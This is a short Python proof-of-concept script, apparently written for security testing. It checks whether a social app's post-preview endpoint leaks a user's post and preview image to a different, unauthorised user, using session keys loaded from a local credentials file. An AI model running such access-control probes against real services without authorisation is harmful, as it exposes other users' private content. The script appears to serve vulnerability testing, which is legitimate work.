#!/usr/bin/env python3

import json
import requests
import sys

# Load credentials and resources
with open('data/credentials.json', 'r') as f:
    creds = json.load(f)

with open('data/resources_data.json', 'r') as f:
    resources = json.load(f)

# Get Ahmed's session key
ahmed_user = next(u for u in creds['users'] if 'Ahmed' in u['name'])
session_key = ahmed_user['session-key']
headers = {
    **creds['default_headers'],
    'session-key': session_key
}

# Get Ahmed's bowl feed ID
feed_id = resources['ahmed_create_post_in_own_bowl']['request']['json']['feedId']

# Create a unique post
unique_text = f"preview leak test {sys.argv[1] if len(sys.argv) > 1 else 'default'}"
post_data = {
    'feedId': feed_id,
    'messageData': {'text': unique_text, 'linkPreviewDisabled': True},
    'messageType': 0,
    'signType': 0,
    'userDefinedMentions': []
}

print(f"Creating post with text: {unique_text}")
print(f"Feed ID: {feed_id}")

response = requests.post(
    f"{creds['base_url']}/post",
    headers=headers,
    json=post_data,
    timeout=30
)

if response.status_code == 200:
    post_data = response.json()
    post_id = post_data['_id']
    print(f"✅ Created post: {post_id}")
    print(f"Text: {post_data['text']}")

    # Test preview access with John (unauthorized)
    john_user = next(u for u in creds['users'] if 'John' in u['name'])
    john_session_key = john_user['session-key']
    john_headers = {
        **creds['default_headers'],
        'session-key': john_session_key
    }

    print(f"\nTesting preview access as John...")
    preview_response = requests.get(
        f"{creds['base_url']}/post/{post_id}/preview",
        headers=john_headers,
        timeout=30
    )

    print(f"Preview response status: {preview_response.status_code}")
    if preview_response.status_code == 200:
        preview_data = preview_response.json()
        print(f"🚨 PREVIEW LEAK CONFIRMED!")
        print(f"Preview URL: {preview_data.get('url')}")
        print(f"Size: {preview_data.get('defaultPreviewImageSize')}")

        # Try to fetch the actual image
        print(f"\nFetching preview image directly...")
        img_response = requests.get(preview_data.get('url'), timeout=30)
        print(f"Image fetch status: {img_response.status_code}")
        print(f"Content-Type: {img_response.headers.get('content-type')}")
        print(f"Content-Length: {len(img_response.content)} bytes")
    else:
        print(f"No preview leak detected")

else:
    print(f"❌ Failed to create post: {response.status_code}")
    print(response.text)
    sys.exit(1)